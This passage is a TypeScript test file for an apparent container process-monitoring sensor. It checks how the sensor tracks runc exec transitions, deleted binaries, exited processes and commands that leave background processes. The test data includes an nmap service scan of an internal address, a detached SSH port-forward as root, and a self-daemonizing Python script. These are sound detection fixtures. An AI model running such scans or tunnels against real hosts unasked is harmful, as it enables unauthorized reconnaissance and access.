		const listed = [501, 601, 602, 603, 604, 605, 606, 700, 701, 710, 711, 712, 713, 714, 715, 800];
		writeFileSync(procs, `${listed.join("\n")}\n`);
		const sensor = spawn(
			"python3",
			[
				"-I",
				tree.script,
				"--proc",
				tree.proc,
				"--data",
				tree.data,
				"--sysfs",
				tree.sysfs,
				"--fast",
				"0.2",
				"--interval",
				"60",
				"--debounce",
				"0.3",
			],
			{ stdio: "ignore" },
		);
		/** The next sample after `seq` that passes `test`. */
		const next = (seq: number, test: (sample: FakeSample) => boolean) =>
			waitFor(() => {
				const sample = latest(tree);
				return sample.seq > seq && test(sample) ? sample : undefined;
			});
		const running = (text: string) => (sample: FakeSample) =>
			sample.processes.some((record) => record.hostPid === 9001 && record.argv.join(" ") === text);
		const journalOf = (pid: number): FakeRecord[] =>
			readFileSync(join(tree.data, "journal.jsonl"), "utf8")
				.split("\n")
				.filter((line) => line)
				.map((line) => JSON.parse(line) as FakeRecord)
				.filter((record) => record.hostPid === pid);
		try {
			const first = await waitFor(() => {
				const sample = existsSync(join(tree.data, "latest.json")) ? latest(tree) : undefined;
				return sample && sample.processes.length > 0 ? sample : undefined;
			});
			// The first moment of an exec: the runtime's own process, "runc init" from a memory file,
			// before it is the command. A tick that falls on it must not freeze this as the process.
			tree.add({
				pid: 9001,
				parent: 400,
				inner: 50,
				name: "runc:[2:INIT]",
				argv: ["runc", "init"],
				exeLink: "/memfd:runc (deleted)",
				cwd: "/var/lib/docker/merged",
			});
			writeFileSync(procs, `${listed.join("\n")}\n9001\n`);
			const setup = await next(first.seq, running("runc init"));
			expect(byPid(setup, 9001)).toMatchObject({ comm: "runc:[2:INIT]", exe: "/memfd:runc", exeDeleted: true });
			expect(byPid(setup, 9001).origin).toBeUndefined();
			expect(setup.evidence["9001"]?.maps).toBeUndefined();

			// The same process is the command now, with the marker of the console exec that asked for it.
			rmSync(join(tree.proc, "9001"), { recursive: true, force: true });
			writeFileSync(join(tree.data, "commands.json"), JSON.stringify({ "exec-runc": "nmap -sV 10.0.0.5" }));
			tree.add({
				pid: 9001,
				parent: 400,
				inner: 50,
				name: "sh",
				argv: ["sh", "-c", "nmap -sV 10.0.0.5"],
				exe: "usr/bin/sh",
				env: ["SENTINEL_BASH_EXEC_ID=exec-runc", PATH],
				maps: "1000-2000 r-xp 00000000 fd:01 100 /usr/bin/dash\n",
			});
			const command = await next(setup.seq, running("sh -c nmap -sV 10.0.0.5"));
			expect(command.trigger).toBe("change");
			expect(byPid(command, 9001).origin).toMatchObject({
				kind: "bash",
				id: "exec-runc",
				issued: true,
				typed: { commands: [{ w: "nmap", a: ["-sV", "10.0.0.5"] }] },
			});
			// The journal keeps both, and the command gets evidence of its own.
			expect(journalOf(9001).map((record) => record.argv)).toEqual([
				["runc", "init"],
				["sh", "-c", "nmap -sV 10.0.0.5"],
			]);
			expect(command.evidence["9001"]?.maps).toBeDefined();

			// A binary replaced on disk is still the same program: the record stays and is marked deleted.
			unlinkSync(join(tree.proc, "9001", "exe"));
			symlinkSync(`${join(tree.files, "usr/bin/sh")} (deleted)`, join(tree.proc, "9001", "exe"));
			request(tree, "scan-1.json", { slow: false });
			const replaced = await next(command.seq, (sample) => sample.trigger === "manual");
			expect(byPid(replaced, 9001)).toMatchObject({ exe: join(tree.files, "usr/bin/sh"), exeDeleted: true });
			expect(journalOf(9001)).toHaveLength(2);

			// A process that leaves is reported with the time the collector noticed.
			rmSync(join(tree.proc, "9001"), { recursive: true, force: true });
			writeFileSync(procs, `${listed.join("\n")}\n`);
			const gone = await next(replaced.seq, (sample) => sample.ended.some((entry) => entry.hostPid === 9001));
			expect(gone.ended.find((entry) => entry.hostPid === 9001)).toEqual({
				hostPid: 9001,
				start: 90017,
				at: expect.any(Number),
			});
		} finally {
			sensor.kill("SIGTERM");
		}
	});

	it("reads a command as leaving a process behind only when it says so in command position", () => {
		const tree = fakeTree();
		tree.add({ pid: 501, parent: 400, inner: 1, name: "sleep", argv: ["sleep", "infinity"] });
		writeFileSync(join(tree.data, "target.json"), JSON.stringify({ containerId: CONTAINER }));
		const commands: Record<string, [string, boolean]> = {
			"code-setsid": [
				"printf 'import os, time\\nos.fork() and os._exit(0)\\nos.setsid()\\ntime.sleep(600)\\n' > /tmp/d.py && python3 /tmp/d.py",
				false,
			],
			"echo-words": ["echo setsid nohup screen tmux", false],
			setsid: ["setsid python3 /tmp/d.py", true],
			"nohup-amp": ["python3 -m http.server 9000 -d /tmp/www >/dev/null 2>&1 &", true],
			service: ["sudo service postgresql start", true],
			"systemctl-start": ["systemctl start ssh", true],
			"systemctl-status": ["systemctl status ssh", false],
			"init-d": ["/etc/init.d/ssh start", true],
			tmux: ["tmux new -d -s work", true],
			"ssh-detach": ["ssh -fN -L 8080:localhost:80 root@10.0.0.5", true],
			"ssh-config": ["ssh -F /tmp/ssh.conf root@10.0.0.5", false],
		};
		const journal: Record<string, string> = {};
		Object.entries(commands).forEach(([id, [text]], index) => {
			journal[id] = text;
			tree.add({
				pid: 930 + index,
				parent: 501,
				inner: 60 + index,
				name: "python3",
				argv: ["python3", "/tmp/d.py"],
				exe: "usr/bin/python3",
				env: [`SENTINEL_BASH_EXEC_ID=${id}`, PATH],
			});
		});
		writeFileSync(join(tree.data, "commands.json"), JSON.stringify(journal));
		const sample = run(tree, "--once");
		Object.entries(commands).forEach(([id, [, background]], index) => {
			expect(byPid(sample, 930 + index).origin?.typed?.background, id).toBe(background);
		});
	});
});
